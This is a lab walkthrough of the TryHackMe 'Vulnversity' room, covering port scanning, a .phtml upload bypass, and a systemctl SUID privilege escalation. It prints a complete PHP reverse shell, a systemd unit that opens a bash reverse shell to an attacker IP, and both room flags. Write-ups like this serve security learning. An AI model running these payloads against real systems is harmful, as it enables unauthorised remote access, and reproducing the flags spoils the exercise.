[THM](https://tryhackme.com/room/vulnversity)

I started with an nmap scan 
```zsh
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 3.0.5
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
3128/tcp open  http-proxy  Squid http proxy 4.10
3333/tcp open  http        Apache httpd 2.4.41 ((Ubuntu))
```

`http` is open here on the port `3333` so, I've tried `gobuster` to brute-force directories and files. 

>Don't forget to specify port in gobuster with the format `ip:port`

```zsh
css                  (Status: 301) [Size: 319] 
fonts                (Status: 301) [Size: 321] 
images               (Status: 301) [Size: 322] 
index.html           (Status: 200) [Size: 33014]
index.html           (Status: 200) [Size: 33014]
internal             (Status: 301) [Size: 324] 
js                   (Status: 301) [Size: 318] 
server-status        (Status: 403) [Size: 280]
```
in this scan results there is interesting path called `internal`, I accessed it and saw a file upload section. I tried uploading a basic `.php reverse shell` and it said extension not allowed, so I need to use another php extensions when are `php1, php2, php3, php4, phtml`

after uploading the reverse shell with extension `.phtml` it said 'Success'

```php
<?php

set_time_limit (0);
$VERSION = "1.0";
$ip = 'your.IP.goes.here';  
$port = 1234;       
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

if (function_exists('pcntl_fork')) {

	$pid = pcntl_fork();
	
	if ($pid == -1) {
		printit("ERROR: Can't fork");
		exit(1);
	}
	
	if ($pid) {
		exit(0);  
	}

	if (posix_setsid() == -1) {
		printit("Error: Can't setsid()");
		exit(1);
	}

	$daemon = 1;
} else {
	printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

chdir("/");

umask(0);

$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
	printit("$errstr ($errno)");
	exit(1);
}

$descriptorspec = array(
   0 => array("pipe", "r"),  
   1 => array("pipe", "w"), 
   2 => array("pipe", "w")   
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
	printit("ERROR: Can't spawn shell");
	exit(1);
}

stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {

	if (feof($sock)) {
		printit("ERROR: Shell connection terminated");
		break;
	}

	if (feof($pipes[1])) {
		printit("ERROR: Shell process terminated");
		break;
	}

	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	if (in_array($sock, $read_a)) {
		if ($debug) printit("SOCK READ");
		$input = fread($sock, $chunk_size);
		if ($debug) printit("SOCK: $input");
		fwrite($pipes[0], $input);
	}
	
	if (in_array($pipes[1], $read_a)) {
		if ($debug) printit("STDOUT READ");
		$input = fread($pipes[1], $chunk_size);
		if ($debug) printit("STDOUT: $input");
		fwrite($sock, $input);
	}

	if (in_array($pipes[2], $read_a)) {
		if ($debug) printit("STDERR READ");
		$input = fread($pipes[2], $chunk_size);
		if ($debug) printit("STDERR: $input");
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}

?> 
```

after uploading i still don't know to trigger the revshell. tried using gobuster to find something to trigger. I used the following command
```
gobuster dir -u http://ip/internal -w /usr/share/dirb/wordlists/common.txt -q
```

```zsh
css                  (Status: 301) [Size: 328] 
index.php            (Status: 200) [Size: 525]
uploads              (Status: 301) [Size: 332]
```
got the `/uploads` accessed it, saw my uploaded file there.

> before accessing the reverse shell, we need to setup a listener with following command: 
> `nc -lnvp 1234` '1234' is the in the php revshell, we are allowed to change it (completely optional)

after the making the netcat listener active, I accessed it and got the reverse shell as `www-data`

tried to find the user flag which is located in `/home/bill/user.txt`
```Flag
8bd7992fbe8a6ad22a63361004cfcedb
```

I transferred `LinEnum.sh` to target machine via python http.server

after enumerating I found some misconfigured files in SUID section

```zsh
[-] SUID files:
-rwsr-xr-x 1 root root 41552 Feb  6  2024 /usr/bin/newuidmap
-rwsr-xr-x 1 root root 85064 Feb  6  2024 /usr/bin/chfn
-rwsr-xr-x 1 root root 45648 Feb  6  2024 /usr/bin/newgidmap
-rwsr-xr-x 1 root root 166056 Apr  4  2023 /usr/bin/sudo
-rwsr-xr-x 1 root root 53040 Feb  6  2024 /usr/bin/chsh
-rwsr-xr-x 1 root root 68208 Feb  6  2024 /usr/bin/passwd
-rwsr-xr-x 1 root root 31032 Feb 21  2022 /usr/bin/pkexec
-rwsr-xr-x 1 root root 44784 Feb  6  2024 /usr/bin/newgrp
-rwsr-xr-x 1 root root 88464 Feb  6  2024 /usr/bin/gpasswd
-rwsr-sr-x 1 daemon daemon 55560 Nov 12  2018 /usr/bin/at
-rwsr-xr-x 1 root root 159304 Jan 15  2025 /usr/lib/snapd/snap-confine
-rwsr-xr-x 1 root root 22840 Feb 21  2022 /usr/lib/policykit-1/polkit-agent-helper-1
-rwsr-xr-x 1 root root 477672 Apr 11  2025 /usr/lib/openssh/ssh-keysign
-rwsr-xr-x 1 root root 14488 Jul  8  2019 /usr/lib/eject/dmcrypt-get-device
-rwsr-xr-- 1 root messagebus 51344 Oct 25  2022 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
-rwsr-xr-x 1 root root 866448 Feb  3  2022 /usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
-rwsr-xr-x 1 root root 67816 Apr  9  2024 /bin/su
-rwsr-xr-x 1 root root 55528 Apr  9  2024 /bin/mount
-rwsr-xr-x 1 root root 39144 Apr  9  2024 /bin/umount
-rwsr-xr-x 1 root root 996584 Jun 17  2024 /bin/systemctl
-rwsr-xr-x 1 root root 39144 Mar  7  2020 /bin/fusermount
-rwsr-xr-x 1 root root 180753 Apr  5  2025 /snap/snapd/24505/usr/lib/snapd/snap-confine
-rwsr-xr-x 1 root root 85064 Feb  6  2024 /snap/core20/2582/usr/bin/chfn
-rwsr-xr-x 1 root root 53040 Feb  6  2024 /snap/core20/2582/usr/bin/chsh
-rwsr-xr-x 1 root root 88464 Feb  6  2024 /snap/core20/2582/usr/bin/gpasswd
-rwsr-xr-x 1 root root 55528 Apr  9  2024 /snap/core20/2582/usr/bin/mount
-rwsr-xr-x 1 root root 44784 Feb  6  2024 /snap/core20/2582/usr/bin/newgrp
-rwsr-xr-x 1 root root 68208 Feb  6  2024 /snap/core20/2582/usr/bin/passwd
-rwsr-xr-x 1 root root 67816 Apr  9  2024 /snap/core20/2582/usr/bin/su
-rwsr-xr-x 1 root root 166056 Apr  4  2023 /snap/core20/2582/usr/bin/sudo
-rwsr-xr-x 1 root root 39144 Apr  9  2024 /snap/core20/2582/usr/bin/umount
-rwsr-xr-- 1 root systemd-network 51344 Oct 25  2022 /snap/core20/2582/usr/lib/dbus-1.0/dbus-daemon-launch-helper
-rwsr-xr-x 1 root root 477672 Apr 11  2025 /snap/core20/2582/usr/lib/openssh/ssh-keysign
-rwsr-xr-x 1 root root 48200 Apr  2  2025 /sbin/mount.cifs
```

so, systemctl is in the SUID. It means we can start a service which give us a root shell

save the file as `start.service` in the target machine
```
[Unit]
Description=idk

[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/192.168.168.38/9090 0>&1'

[Install]
WantedBy=multi-user.target
```

also set a listener on the attacker machine `nc -lnvp 9090` , then enable the service
`systemctl enable </tmp/start.service>` after enabling just start the service by `systemctl start start` and you ll get the root shell in netcat tab, then just read the root flag by `cat ~/root.txt` 

```Flag
a58ff8579f0a9270368d33a9966c7fd5
```

